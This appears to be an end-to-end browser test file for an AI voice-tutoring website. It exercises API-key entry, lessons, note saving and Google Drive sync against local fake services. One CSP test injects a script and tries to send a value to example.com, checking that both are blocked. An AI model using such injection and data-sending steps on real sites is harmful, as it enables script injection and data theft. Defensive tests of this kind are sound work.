// 網站版在真的 Chrome 走一次：自帶 key 上課、關掉再接、筆記、Google 登入同步、CSP。Google 全部是本機的假服務
'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { browser, CHROME } = require('../../tools/shot');
const { build, serve } = require('../../tools/build-site');
const { startMock } = require('../mock/live');
const { startGoogle } = require('./fake-google');

const ID = '02-data-structures/01-intrusive-list', KEY = 'fake-key-for-tests-0123456789', VIEW = { width: 1280, height: 900, theme: 'light' };
const skip = !fs.existsSync(CHROME) && `找不到 Chrome（${CHROME}）`;
const q = JSON.stringify;

async function site(t) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'site-')), gemini = await startMock(), google = await startGoogle(), out = path.join(dir, 'dist');
  build({ out, site: { mock: true, gemini: { httpBase: gemini.httpBase, wsBase: gemini.wsBase }, driveBase: google.base, gisSrc: `${google.base}/gis.js`, googleClientId: 'test.apps.googleusercontent.com', syncDelay: 50 } });
  const s = await serve(out);
  t.after(() => { s.closeAllConnections(); s.close(); gemini.close(); google.close(); fs.rmSync(dir, { recursive: true, force: true }); });
  return { gemini, google, url: `http://localhost:${s.address().port}` };
}
function driver(b) {
  const until = async (expr, what) => { let v; for (let i = 0; i < 200; i++) { v = await b.js(expr); if (v) return v; await new Promise(r => setTimeout(r, 50)); } throw new Error(`等不到：${what || expr}\n${await b.js(`(document.querySelector('.tv:not([hidden])')||document.querySelector('main')||document.body).innerText.slice(-1200)`)}`); };
  return { until, has: (s, w) => until(`document.body.innerText.includes(${q(s)})`, w || s),
    click: s => b.js(`(()=>{const e=document.querySelector(${q(s)});if(!e||e.disabled)throw new Error('按不到 '+${q(s)});e.click()})()`),
    press: s => until(`(()=>{const e=[...document.querySelectorAll('button')].find(b=>b.textContent.includes(${q(s)})&&(b.offsetParent||(!b.hidden&&b.closest('.tv-more')))&&!b.disabled);if(e&&!e.offsetParent)document.querySelector('.tv-dots').click();if(e)e.click();return !!e})()`, `按鈕「${s}」`) };
}
const fill = (b, key, remember) => b.js(`(()=>{const [k,r,a]=document.querySelectorAll('.tk input');k.value=${q(key)};r.checked=${!!remember};a.checked=true;document.querySelector('.tk button').click()})()`);

test('網站版：貼 key、上課、重新整理後接著上、下課存筆記', { skip, timeout: 120000 }, async t => {
  const s = await site(t);
  await browser(async b => {
    const p = driver(b), lesson = `${s.url}/codestory/${ID}`, quiet = () => b.js('AudioContext.prototype.resume=async()=>{}');
    await b.open(lesson, VIEW);
    await p.until(`document.querySelector('.tv-open')`); await p.click('.tv-open');
    await p.until(`document.querySelector('.tk')`, 'key 表單'); assert.equal(await b.js(`document.querySelector('[data-do=start]').disabled`), true);
    await b.js(`document.querySelector('.tk button').click()`); assert.equal(await b.js(`!!document.querySelector('.tk')`), true, '沒勾同意不能送出');
    await fill(b, 'bad key'); await p.has('這不像 API key');
    await fill(b, KEY);
    assert.deepEqual(await b.js(`[sessionStorage.getItem('tutor:key'),localStorage.getItem('tutor:key')]`), [KEY, null], '預設只留在分頁');
    await quiet(); await p.click('[data-do=start]');
    // 連續作答直到第 2 節出題
    for (let i = 0; i < 8 && !(await b.js(`/第 2 節/.test(document.querySelector('.tv-body').textContent)&&!!document.querySelector('.tv .tq-opt:not([disabled])')`)); i++) {
      await p.until(`document.querySelector('.tv .tq-opt:not([disabled])')||document.querySelector('[data-do=next]:not([hidden])')||/第 2 節/.test(document.querySelector('.tv-body').textContent)`, '題目');
      await b.js(`(document.querySelector('.tv .tq-opt:not([disabled])')||document.querySelector('[data-do=next]:not([hidden])'))?.click()`); await new Promise(r => setTimeout(r, 300));
    }
    await p.until(`/第 2 節/.test(document.querySelector('.tv-body').textContent)`, '第 2 節');
    const mark = await p.until(`JSON.parse(localStorage.getItem('tutor:progress')||'{}')[${q(ID)}]?.[1]`); assert.equal(mark.by, 'lesson'); assert.ok(mark.at > 1e12);
    assert.equal(s.gemini.log.mints[0].key, KEY); assert.equal(await b.js(`performance.getEntriesByType('resource').some(r=>r.name.includes(${q(KEY)}))`), false);

    await b.open(`${lesson}?tutor`, VIEW); await quiet();
    const before = s.gemini.log.mints.length;
    await b.js(`AudioContext.prototype.resume=()=>new Promise(r=>setTimeout(r,400))`); // 模擬還在等麥克風授權
    await p.press('接著上次的第 2 節'); await b.js(`for(const k of ['again','start'])document.querySelector('[data-do='+k+']').click()`); await new Promise(r => setTimeout(r, 150)); await b.js(`document.querySelector('[data-do=again]').click()`); await p.until(`document.querySelector('.tv .tq-opt:not([disabled])')`, '接回來的題目');
    await new Promise(r => setTimeout(r, 600)); assert.equal(s.gemini.log.mints.length - before, 1, '連按不能開兩堂課');
    await p.press('結束並存筆記'); await p.has('筆記和逐字稿已存'); await p.has('下載筆記'); await p.has('下載逐字稿');
    await b.open(`${s.url}/settings`, VIEW); await p.until(`document.querySelectorAll('.notes li b').length===1`, '設定頁的筆記');
    await p.has('關掉這個分頁就清除');

    await t.test('CSP：頁面被塞進的 script 不執行，也不能把資料送到別的網站', async () => {
      await b.open(lesson, VIEW);
      const r = await b.js(`(async()=>{const s=document.createElement('script');s.textContent='window.pwned=1';document.body.append(s);let sent=true;await fetch('https://example.com/?k=1',{mode:'no-cors'}).catch(()=>{sent=false});return [window.pwned||0,sent]})()`);
      assert.deepEqual(r, [0, false]);
    });
  });
});

test('網站版：Google 登入後同步，換裝置拿得到；換帳號先問；登出、刪除、清除', { skip, timeout: 120000 }, async t => {
  const s = await site(t), { drive } = s.google, cloud = () => { const f = [...drive.files.values()][0]; return f ? JSON.parse(f.text).progress : null; };
  const seed = p => `localStorage.setItem('tutor:progress',${q(JSON.stringify(p))})`, state = `JSON.parse(localStorage.getItem('tutor:progress')||'{}')`;
  await browser(async b => {
    const p = driver(b), open = f => b.open(`${s.url}/${f}`, VIEW);
    await open('settings'); await b.js(seed({ [ID]: { 1: { s: 'passed', by: 'quiz' } } })); await open('settings');
    await p.press('用 Google 帳號登入'); await p.has('已登入：測試者'); await p.has('進度已同步');
    assert.deepEqual(await b.js('window.__asked'), { id: 'test.apps.googleusercontent.com', scope: 'https://www.googleapis.com/auth/drive.appdata' });
    assert.equal(cloud()[ID][1].s, 'passed');

    await open(`codestory/${ID}`); await p.until(`document.querySelector('#s2 .tp button')`); await p.click('#s2 .tp [data-k=review]');
    for (let i = 0; cloud()[ID][2]?.s !== 'review'; i++) { assert.ok(i < 100, '改了進度沒有自動同步'); await new Promise(r => setTimeout(r, 50)); }
    // 重新作答：清掉的結果要傳上去；帶著舊結果的另一台再同步，也不能蓋回來
    const status = async (n, v) => { for (let i = 0; cloud()[ID][n]?.s !== v; i++) { assert.ok(i < 100, `雲端第 ${n} 節不是 ${v}`); await new Promise(r => setTimeout(r, 50)); } };
    const c = require(`../bank/${ID}.json`).sections[2].confirm[0];
    await p.click(`#q-${c.id} .tq-opt[data-i="${c.options.findIndex(o => o.correct)}"]`); await status(3, 'passed'); const old = cloud();
    await p.click(`#q-${c.id} .tq-redo`); await status(3, 'open');
    await b.js(seed(old)); await open('settings'); await p.press('立即同步');
    await p.until(`${state}[${q(ID)}]?.[3]?.s==='open'`, '舊的結果沒有蓋回來'); assert.equal(cloud()[ID][3].s, 'open');
    await b.js(`localStorage.clear()`); await open('settings'); await p.press('立即同步');
    await p.until(`${state}[${q(ID)}]?.[2]?.s==='review'`, '另一台拿到進度');

    drive.user = { displayName: '別人', permissionId: 'p2' }; drive.files.clear();
    await p.press('登出'); await p.press('用 Google 帳號登入'); await p.has('要怎麼處理？');
    assert.equal(drive.files.size, 0, '還沒選之前不能把進度送到別的帳號');
    await p.press('改用這個帳號的進度'); await p.has('已登入：別人'); await p.until(`Object.keys(${state}).length===0`, '換成新帳號的進度');

    drive.fail = 401; await p.press('立即同步'); await p.until(`[...document.querySelectorAll('button')].some(e=>e.textContent==='用 Google 帳號登入'&&!e.disabled)`, '401 之後要重新登入'); drive.fail = null; // 等到按鈕出現才恢復，太早恢復會變成同步成功
    await p.press('用 Google 帳號登入'); await p.has('已登入：別人');
    await b.js(seed({ [ID]: { 3: { s: 'passed', by: 'manual', at: 5 } } })); await p.press('立即同步'); for (let i = 0; !cloud(); i++) { assert.ok(i < 100); await new Promise(r => setTimeout(r, 50)); }
    await p.press('刪除雲端進度');
    await b.js(`window.TutorProgress.set(${q(ID)},4,'passed','manual')`); for (let i = 0; !cloud()[ID][4]; i++) { assert.ok(i < 100); await new Promise(r => setTimeout(r, 50)); } // 中間同步了一次，確認的狀態要還在
    await p.press('確定刪除雲端進度'); await p.has('雲端的進度已刪除'); assert.equal(drive.files.size, 0);
    await p.press('全部清除'); await p.press('確定全部清除'); await p.until(`!Object.keys(localStorage).some(k=>k.startsWith('tutor:progress'))&&document.readyState==='complete'`, '清除');
  });
});

test('網站版：沒有設定 client ID 時，不載入 Google 程式，其他功能照常', { skip, timeout: 60000 }, async t => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'site-')), out = path.join(dir, 'dist'); build({ out, site: { googleClientId: '' } }); const s = await serve(out);
  t.after(() => { s.closeAllConnections(); s.close(); fs.rmSync(dir, { recursive: true, force: true }); });
  await browser(async b => {
    const p = driver(b), base = `http://localhost:${s.address().port}`;
    await b.open(`${base}/settings`, VIEW); await p.has('還沒有開放 Google 登入');
    assert.equal(await b.js(`[...document.scripts].some(s=>/google/.test(s.src))`), false);
    await fill(b, KEY, true); await p.has('已儲存在這台裝置'); await p.press('移除'); assert.equal(await b.js(`localStorage.getItem('tutor:key')`), null);
    await b.open(`${base}/codestory/${ID}`, VIEW); await p.until(`document.querySelector('.tv-open')`); assert.ok(await b.js(`!!document.querySelector('.tq')`));
  });
});

test('網站版：作答後，教材上要講的地方有外框、捲進畫面；換題時舊題收掉', { skip, timeout: 60000 }, async t => {
  const s = await site(t);
  await browser(async b => {
    const p = driver(b); await b.open(`${s.url}/codestory/${ID}`, VIEW);
    await p.until(`document.querySelector('.tv-open')`); await p.click('.tv-open'); await p.until(`document.querySelector('.tk')`); await fill(b, KEY);
    // 家教完全不呼叫標示工具
    await b.js(`AudioContext.prototype.resume=async()=>{};window.WebSocket=class{constructor(){this.readyState=1;window.__ws=this;setTimeout(()=>{this.onopen();this.rx({setupComplete:{}})},20)}send(){}close(){}rx(o){this.onmessage({data:JSON.stringify(o)})}};window.say=t=>__ws.rx({serverContent:{outputTranscription:{text:t},turnComplete:true}})`);
    await p.click('[data-do=start]'); await p.has('換你'); await b.js(`say('來看一題。')`);
    await p.until(`document.querySelector('.tv .tq-opt:not([disabled])')`, '探底題'); assert.equal(await b.js(`document.querySelectorAll('.tv-now').length`), 0);
    await p.click('.tv .tq-opt:not([disabled])');
    await p.until(`(()=>{const e=document.querySelector('#s1 .tv-now');if(!e)return false;const r=e.getBoundingClientRect();return getComputedStyle(e).outlineStyle==='solid'&&r.top<innerHeight&&r.bottom>0})()`, '標示在畫面裡');
    await b.js(`say(${q('這一段是講解。'.repeat(12))})`); await b.js(`say('<tool_call> show_question{kind:confirm} </tool_call>')`);
    await p.until(`document.querySelectorAll('.tv .tq').length===2`, '確認題'); assert.ok(await b.js(`!!document.querySelector('#s1 .tv-now')`), '出題後標示還在');
  });
});

test('網站版：自己捲到別節不會換節也不會送訊息給家教；有按鈕回到上課位置；換節不搶畫面', { skip, timeout: 60000 }, async t => {
  const s = await site(t);
  for (const view of [VIEW, { width: 390, height: 844, theme: 'light' }]) await browser(async b => {
    const p = driver(b); await b.open(`${s.url}/codestory/${ID}`, view);
    await p.until(`document.querySelector('.tv-open')`); await p.click('.tv-open'); await p.until(`document.querySelector('.tk')`); await fill(b, KEY);
    await b.js(`AudioContext.prototype.resume=async()=>{};window.conns=0;window.sent=[];window.WebSocket=class{constructor(){conns++;this.readyState=1;window.__ws=this;setTimeout(()=>{this.onopen();this.rx({setupComplete:{}})},20)}send(m){sent.push(m)}close(){}rx(o){this.onmessage({data:JSON.stringify(o)})}};
      window.say=t=>__ws.rx({serverContent:{outputTranscription:{text:t},turnComplete:true}});window.top_=n=>Math.round(document.getElementById('s'+n).getBoundingClientRect().top);
      window.browse=n=>{dispatchEvent(new WheelEvent('wheel'));document.getElementById('s'+n).scrollIntoView({behavior:'instant'})}`);
    const back = `(()=>{const e=document.querySelector('.tv-back');return e.hidden?null:e.textContent})()`, wait = ms => new Promise(r => setTimeout(r, ms));
    await p.click('[data-do=start]'); await p.has('換你'); await b.js(`say('來看一題。')`); await p.until(`document.querySelector('.tv .tq-opt:not([disabled])')`, '探底題'); await wait(150);
    assert.equal(await b.js(back), null, '就在上課的那一節，不用按鈕');
    // 還沒有任何標示時，一路往下捲
    const before = await b.js(`[conns,sent.length]`);
    for (const n of [2, 3, 4]) { await b.js(`browse(${n})`); await wait(120); }
    await p.until(`${back}==='回到目前上課位置（第 1 節）'`, '回去的按鈕');
    assert.deepEqual(await b.js(`[conns,sent.length]`), before, '捲動不會送任何東西給家教'); assert.ok(!(await b.js(`/第 2 節/.test(document.querySelector('.tv-body').innerText)`)));
    const r = await b.js(`(()=>{const a=document.querySelector('.tv-back').getBoundingClientRect(),e=document.elementFromPoint(a.x+a.width/2,a.y+a.height/2);return [e.className.includes('tv-back'),a.left>=0&&a.right<=innerWidth]})()`); assert.deepEqual(r, [true, true], '按鈕沒有被蓋住或超出畫面');
    await p.click('.tv-back'); await p.until(`top_(1)>=0&&top_(1)<innerHeight/2`, '回到第 1 節'); await wait(150); assert.equal(await b.js(back), null);
    // 有標示之後捲走，回到標示的地方
    await p.click('.tv .tq-opt:not([disabled])'); await p.until(`document.querySelector('#s1 .tv-now')`, '標示'); await b.js(`browse(3)`); await p.until(back, '有標示時的按鈕'); await p.click('.tv-back');
    await p.until(`(()=>{const r=document.querySelector('#s1 .tv-now').getBoundingClientRect();return r.top<innerHeight&&r.bottom>0})()`, '回到標示');
    // 正在看別的地方時家教換節：畫面不動，按鈕改指新的那一節
    await b.js(`browse(4)`); await wait(150); const y = await b.js('scrollY');
    await b.js(`__ws.rx({serverContent:{inputTranscription:{text:'跳過這一節'}}})`);
    await b.js(`__ws.rx({toolCall:{functionCalls:[{id:'n',name:'next_section',args:{skip:true}}]}});say(${q('先跳過這一節。'.repeat(10))})`);
    await p.until(`${back}==='回到目前上課位置（第 2 節）'`, '換節後的按鈕'); assert.equal(await b.js('scrollY'), y, '不搶畫面');
    await p.click('.tv-back'); await p.until(`top_(2)>=0&&top_(2)<innerHeight/2`, '回到第 2 節');
    // 下課後不再出現
    await b.js(`browse(4)`); await p.until(back); await p.press('結束並存筆記'); await p.until(`!(${back})`, '下課後收掉');
  });
});

test('網站版：答錯兩次講完後停在這一節，可以繼續問；按「進入下一節」才換', { skip, timeout: 60000 }, async t => {
  const s = await site(t);
  for (const view of [VIEW, { width: 390, height: 844, theme: 'light' }]) await browser(async b => {
    const p = driver(b); await b.open(`${s.url}/codestory/${ID}`, view);
    await p.until(`document.querySelector('.tv-open')`); await p.click('.tv-open'); await p.until(`document.querySelector('.tk')`); await fill(b, KEY);
    await b.js(`AudioContext.prototype.resume=async()=>{};window.conns=0;window.WebSocket=class{constructor(){conns++;this.readyState=1;window.__ws=this;setTimeout(()=>{this.onopen();this.rx({setupComplete:{}})},20)}send(){}close(){}rx(o){this.onmessage({data:JSON.stringify(o)})}};
      window.say=t=>__ws.rx({serverContent:{outputTranscription:{text:t},turnComplete:true}});window.call=(name,args={})=>__ws.rx({toolCall:{functionCalls:[{id:'f'+Math.random(),name,args}]}})`);
    const row = `!document.querySelector('[data-do=next]').hidden`, bank = JSON.parse(fs.readFileSync(require('path').join(__dirname, '..', 'bank', `${ID}.json`), 'utf8')), wrong = k => bank.sections[0].confirm[k].options.findIndex(o => !o.correct);
    const open = `document.querySelector('.tv .tq-opt:not([disabled])')`, pick = i => b.js(`[...document.querySelectorAll('.tv .tq-opt:not([disabled])')][${i}].click()`);
    await p.click('[data-do=start]'); await p.has('換你'); await b.js(`say('來看一題。')`); await p.until(open, '探底題'); await pick(1);
    for (const k of [0, 1]) { assert.equal(await b.js(row), false, '還沒結束不顯示'); await b.js(`say(${q('這一段是講解。'.repeat(12))});call('show_question',{kind:'confirm'});say('')`); await p.until(open, `確認題 ${k + 1}`); await pick(wrong(k)); await p.until(`!${open}`); }
    await p.until(row, '進入下一節');
    await b.js(`say(${q('答案是這樣。'.repeat(12))});call('next_section')`); await new Promise(r => setTimeout(r, 1500));
    assert.deepEqual(await b.js(`[conns,${row},/第 2 節/.test(document.querySelector('.tv-body').innerText)]`), [1, true, false]);
    await b.js(`(()=>{const i=document.querySelector('.tv-say input');i.value='為什麼會這樣？';i.form.requestSubmit()})()`); await p.has('為什麼會這樣？'); await b.js(`say('因為先填好了。')`); await p.has('因為先填好了'); assert.equal(await b.js('conns'), 1, '可以繼續問');
    const r = await b.js(`(()=>{const e=document.querySelector('[data-do=next]'),a=e.getBoundingClientRect();return [document.elementFromPoint(a.x+a.width/2,a.y+a.height/2)===e,a.left>=0&&a.right<=innerWidth&&a.bottom<=innerHeight]})()`); assert.deepEqual(r, [true, true], '按鈕看得到、按得到');
    await p.click('[data-do=next]'); await p.until(`conns===2&&/第 2 節/.test(document.querySelector('.tv-body').innerText)`, '第 2 節'); await p.until(`!(${row})`, '換節後收掉');
  });
});

test('網站版：上課中隨時能跳過這一節；手動允許插話會記住並提醒回音；最後一節凸顯結束按鈕', { skip, timeout: 60000 }, async t => {
  const s = await site(t), N = require(`../bank/${ID}.json`).sections.length;
  for (const view of [VIEW, { width: 390, height: 844, theme: 'dark' }]) await browser(async b => {
    const p = driver(b); await b.open(`${s.url}/codestory/${ID}`, view);
    await p.until(`document.querySelector('.tv-open')`); await p.click('.tv-open'); await p.until(`document.querySelector('.tk')`); await fill(b, KEY);
    await b.js(`AudioContext.prototype.resume=async()=>{};window.WebSocket=class{constructor(){this.readyState=1;window.__ws=this;setTimeout(()=>{this.onopen();this.rx({setupComplete:{}})},20)}send(){}close(){}rx(o){this.onmessage({data:JSON.stringify(o)})}};
      window.say=t=>__ws.rx({serverContent:{outputTranscription:{text:t},turnComplete:true}});window.shown=s=>{const e=document.querySelector(s);if(!e||!e.offsetParent)return false;const a=e.getBoundingClientRect(),q=e.closest('.tv').getBoundingClientRect();return a.left>=q.left&&a.right<=q.right&&a.bottom<=innerHeight&&document.elementFromPoint(a.x+a.width/2,a.y+a.height/2)===e}`);
    const skipBtn = `shown('[data-do=skip]')`, box = '.tv-more input', menu = on => b.js(`(()=>{const m=document.querySelector('.tv-more');if(m.hidden===${on})document.querySelector('.tv-dots').click()})()`), warn = `shown('#tv-echo')`;
    assert.equal(await b.js(skipBtn), false, '還沒上課'); assert.deepEqual(await b.js(`[document.querySelector('${box}').checked,${warn}]`), [false, false], '預設自動偵測');
    await p.click('[data-do=start]'); await p.has('換你'); assert.equal(await b.js(skipBtn), false, '平常收在「⋯」'); await menu(true); await p.until(skipBtn, '跳過按鈕');
    await p.click(box); await p.until(warn, '回音提醒'); assert.equal(await b.js(`localStorage.getItem('tutor:duplex')`), '1');
    await p.click(box); await p.until(`!${warn}`); await p.click(box); await p.until(warn);
    // 探底題還沒答、家教正在講，都能跳過
    await b.js(`say('來看一題。')`); await p.until(`document.querySelector('.tv .tq-opt:not([disabled])')`); 
    for (let n = 2; n <= N; n++) { await menu(true); await p.until(skipBtn, `第 ${n - 1} 節的按鈕`); await p.click('[data-do=skip]'); await p.has(`第 ${n} 節：`); }
    await p.has('換你'); await new Promise(r => setTimeout(r, 300)); await menu(true); assert.equal(await b.js(skipBtn), false, '最後一節不顯示'); assert.equal(await b.js(`shown('[data-do=stop]')`), true);
    assert.equal(await b.js(`document.querySelector('[data-do=stop]').classList.contains('main')`), false, '還沒確認完');
    await b.open(`${s.url}/codestory/${ID}`, view); await p.until(`document.querySelector('${box}')?.checked`, '重新整理後還記得');
  });
});

test('網站版：只有目前要作答的題目有高亮；作答、換題、下課後移除，深淺色都看得清楚', { skip, timeout: 60000 }, async t => {
  const s = await site(t);
  for (const view of [VIEW, { width: 390, height: 844, theme: 'dark' }]) await browser(async b => {
    const p = driver(b); await b.open(`${s.url}/codestory/${ID}`, view);
    await p.until(`document.querySelector('.tv-open')`); await p.click('.tv-open'); await p.until(`document.querySelector('.tk')`); await fill(b, KEY);
    await b.js(`AudioContext.prototype.resume=async()=>{};window.WebSocket=class{constructor(){this.readyState=1;window.__ws=this;setTimeout(()=>{this.onopen();this.rx({setupComplete:{}})},20)}send(){}close(){}rx(o){this.onmessage({data:JSON.stringify(o)})}};
      window.say=t=>__ws.rx({serverContent:{outputTranscription:{text:t},turnComplete:true}});window.call=(name,args={})=>__ws.rx({toolCall:{functionCalls:[{id:'f'+Math.random(),name,args}]}});
      window.lit=()=>[...document.querySelectorAll('.tv .tq')].map(e=>getComputedStyle(e).boxShadow!=='none'&&getComputedStyle(e.querySelector('.tq-cur')).display!=='none')`);
    const lit = want => p.until(`JSON.stringify(lit())===${q(JSON.stringify(want))}`, `高亮 ${JSON.stringify(want)}`), teach = q('這一段是講解。'.repeat(12)), confirm = () => b.js(`call('show_question',{kind:'confirm'});say('')`);
    await p.click('[data-do=start]'); await p.has('換你'); await b.js(`say('來看一題。')`); await lit([true]);
    // 對比：把畫出來的顏色換成 sRGB 再算，字和標籤都要達 WCAG AA
    const low = await b.js(`(()=>{const c=document.createElement('canvas').getContext('2d',{willReadFrequently:true}),rgb=v=>{c.clearRect(0,0,1,1);c.fillStyle=v;c.fillRect(0,0,1,1);return [...c.getImageData(0,0,1,1).data]},L=v=>{const [r,g,b]=rgb(v).map(x=>{x/=255;return x<=.03928?x/12.92:((x+.055)/1.055)**2.4});return .2126*r+.7152*g+.0722*b};
      const bg=e=>{for(;e;e=e.parentElement){const v=getComputedStyle(e).backgroundColor;if(rgb(v)[3]>0)return v}};
      return [...document.querySelectorAll('.tv .tq :is(.tq-h b,.tq-h span,.tq-q,.tq-opt,.k)')].map(e=>{const a=L(getComputedStyle(e).color),b=L(bg(e));return [e.className||e.tagName,+((Math.max(a,b)+.05)/(Math.min(a,b)+.05)).toFixed(2)]}).filter(x=>x[1]<4.5)})()`);
    assert.deepEqual(low, [], view.theme);
    await p.click('.tv .tq-opt:not([disabled])'); await lit([false]);
    await b.js(`say(${teach})`); await confirm(); await lit([false, true]);
    // 沒作答就換節：舊題的高亮要收掉
    await b.js(`__ws.rx({serverContent:{inputTranscription:{text:'跳過這一節'}}});call('next_section',{skip:true});say('好。')`); await p.has('第 2 節'); await lit([false, false]);
    await b.js(`say('來看一題。')`); await lit([false, false, true]);
    await p.press('結束並存筆記'); await p.has('筆記和逐字稿已存'); await lit([false, false, false]);
  });
});

/** 假的 Gemini 連線：由測試決定家教說什麼、呼叫什麼。talk(true) 是聲音正在播 */
const FAKE = `AudioContext.prototype.resume=async()=>{};window.WebSocket=class{constructor(){this.readyState=1;window.__ws=this;setTimeout(()=>{this.onopen();this.rx({setupComplete:{}})},20)}send(){}close(){}rx(o){this.onmessage({data:JSON.stringify(o)})}};
  window.say=t=>__ws.rx({serverContent:{outputTranscription:{text:t},turnComplete:true}});window.call=(name,args={})=>__ws.rx({toolCall:{functionCalls:[{id:'f'+Math.random(),name,args}]}});
  window.voice=sec=>{const n=24000*sec,u=new Uint8Array(n*2);let s='';for(let i=0;i<u.length;i+=8192)s+=String.fromCharCode(...u.subarray(i,i+8192));__ws.rx({serverContent:{modelTurn:{parts:[{inlineData:{data:btoa(s),mimeType:'audio/pcm;rate=24000'}}]}}})}`;
const OPEN = `document.querySelector('.tv .tq-opt:not([disabled])')`, TEACH = `say(${q('這一段是講解。'.repeat(12))})`;
async function begin(b, p, url, view, section = 1) {
  await b.open(url, view); await p.until(`document.querySelector('.tv-open')`); await p.click('.tv-open');
  if (await b.js(`!!document.querySelector('.tk')`)) await fill(b, KEY);
  await b.js(FAKE); await b.js(`document.querySelector('.tv select').value=${section}`); await p.click('[data-do=start]'); await p.has('換你');
}
const probe = async (b, p) => { await b.js(`say('來看一題。')`); await p.until(OPEN, '探底題'); };
const confirm = async (b, p) => { await b.js(TEACH); await b.js(`call('show_question',{kind:'confirm'});say('')`); await p.until(OPEN, '確認題'); };
const answer = async (b, p, i) => { await b.js(`[...document.querySelectorAll('.tv .tq-opt:not([disabled])')][${i}].click()`); await p.until(`!${OPEN}`, '判定'); };

test('網站版：課堂上的作答寫回頁面，下課和重新整理後都在；以最近一次為準；進度只由課堂標', { skip, timeout: 60000 }, async t => {
  const s = await site(t), url = `${s.url}/codestory/${ID}`, sec = require(`../bank/${ID}.json`).sections[0], [c1, c2] = sec.confirm;
  const good = c => c.options.findIndex(o => o.correct), bad = c => c.options.findIndex(o => !o.correct), unsure = sec.probe.options.findIndex(o => o.level === 'unsure');
  await browser(async b => {
    const p = driver(b), saved = () => b.js(`Object.fromEntries(Object.entries(JSON.parse(localStorage.getItem('tutor:${ID}')||'{}')).map(([k,v])=>[k,v.i]))`);
    /** 正文上每一題選了第幾個。沒有這一題是 null，沒作答是 -1 */
    const page = () => b.js(`${q([sec.probe.id, c1.id, c2.id])}.map(id=>{const e=document.querySelector('article #q-'+id);return e&&[...e.querySelectorAll('.tq-opt')].findIndex(o=>o.getAttribute('aria-pressed')==='true')})`);
    const mark = () => b.js(`JSON.parse(localStorage.getItem('tutor:progress'))[${q(ID)}][1]`), voice = c => b.js(`call('submit_answer',${JSON.stringify(c)});say('')`);
    const finish = async () => { await p.press('結束並存筆記'); await p.has('筆記和逐字稿已存'); };
    const same = async (want, what) => { assert.deepEqual(await page(), want, what); await b.open(url, VIEW); await p.until(`document.querySelector('.tq')`); assert.deepEqual(await page(), want, `${what}：重新整理後`); };

    // 口頭說不確定 → 探底題對應到那個選項；兩題都答錯
    await begin(b, p, url, VIEW); await probe(b, p); await voice({ question_id: sec.probe.id, choice: 'unsure' }); await p.until(`!${OPEN}`);
    await confirm(b, p); await answer(b, p, bad(c1)); await confirm(b, p); await answer(b, p, bad(c2));
    assert.deepEqual(await saved(), { [sec.probe.id]: unsure, [c1.id]: bad(c1), [c2.id]: bad(c2) });
    assert.deepEqual([(await mark()).s, (await mark()).by], ['review', 'lesson'], '進度是課堂標的，沒有被選擇題再標一次');
    await finish(); assert.ok(await b.js(`!!document.querySelector('article #q-${c1.id}').offsetParent`), '下課後正文的題目回來');
    await same([unsure, bad(c1), bad(c2)], '兩題都錯');

    // 重上：答對第一題，上次的第二題要清掉
    await begin(b, p, url, VIEW); await probe(b, p); await answer(b, p, 0); await confirm(b, p); await answer(b, p, good(c1));
    assert.deepEqual(await saved(), { [sec.probe.id]: 0, [c1.id]: good(c1) }); assert.deepEqual([(await mark()).s, (await mark()).by], ['passed', 'lesson']);
    await finish(); await same([0, good(c1), null], '重上後答對');

    // 第一題說不確定：確認題沒有這個選項，不寫。接著答第二題，上次「第一題答對」和這次矛盾，要讓開
    await begin(b, p, url, VIEW); await probe(b, p); await answer(b, p, 1); await confirm(b, p); await voice({ question_id: c1.id, choice: 'unsure' }); await p.until(`!${OPEN}`);
    assert.deepEqual(await saved(), { [sec.probe.id]: 1, [c1.id]: good(c1) }, '不確定不寫');
    await confirm(b, p); await answer(b, p, good(c2)); assert.deepEqual(await saved(), { [sec.probe.id]: 1, [c2.id]: good(c2) });
    await finish(); await same([1, -1, good(c2)], '只有第二題');

    // 下課後在頁面上照樣能重做，課堂標的進度留著
    await p.click(`#q-${c2.id} .tq-redo`); assert.deepEqual(await page(), [1, -1, null]); assert.equal((await mark()).s, 'passed');
  });
});

test('網站版：手機直放和橫放，控制列都按得到；等作答時看得到題目和兩個選項；實心按鈕最多一顆', { skip, timeout: 60000 }, async t => {
  const s = await site(t), url = `${s.url}/codestory/${ID}`, bank = require(`../bank/${ID}.json`), N = bank.sections.length;
  for (const view of [{ width: 390, height: 664, theme: 'light' }, { width: 844, height: 390, theme: 'dark' }]) await browser(async b => {
    const p = driver(b), side = view.width > view.height, wait = ms => new Promise(r => setTimeout(r, ms));
    const help = () => b.js(`window.hit=e=>{const a=e.getBoundingClientRect();return a.left>=0&&a.right<=innerWidth&&a.top>=0&&a.bottom<=innerHeight&&a.height>=40&&(e===document.elementFromPoint(a.x+a.width/2,a.y+a.height/2)||e.contains(document.elementFromPoint(a.x+a.width/2,a.y+a.height/2)))};
      window.bar=()=>[...document.querySelectorAll('.tv-ft>button,.tv-ft>.tv-say>input,.tv-ft>.tv-say>button')].filter(e=>e.offsetParent)`);
    await begin(b, p, url, view); await help();
    const bar = `bar().map(e=>e.textContent||e.placeholder)`, main = `[...document.querySelectorAll('.tv .tq-btn.main')].filter(e=>e.offsetParent).map(e=>e.textContent)`;
    const reach = async what => { assert.deepEqual(await b.js(`bar().filter(e=>!hit(e)).map(e=>e.outerHTML)`), [], what); assert.equal(await b.js(`new Set(bar().map(e=>Math.round(e.getBoundingClientRect().top))).size`), 1, `${what}：一排`); };
    const box = () => b.js(`(()=>{const r=document.querySelector('.tv').getBoundingClientRect();return [r.left,r.top,r.width,r.height].map(Math.round)})()`);

    // 換你說：打字、暫停、⋯
    assert.deepEqual(await b.js(bar), ['打字', '暫停', '⋯']); await reach('換你說'); assert.deepEqual(await b.js(main), []);
    if (side) { const [x, y, w, h] = await box(); assert.deepEqual([y, h], [0, 390]); assert.ok(Math.abs(w / 844 - .45) < .01); assert.ok(await b.js(`document.querySelector('article').getBoundingClientRect().right`) <= x, '正文讓出右側'); }
    // ⋯ 裡的三項
    await p.click('.tv-dots'); assert.deepEqual(await b.js(`[...document.querySelectorAll('.tv-more>button,.tv-more>label')].filter(e=>e.offsetParent&&hit(e)).map(e=>e.textContent.trim())`), ['跳過這一節', '允許直接插話', '結束並存筆記']);
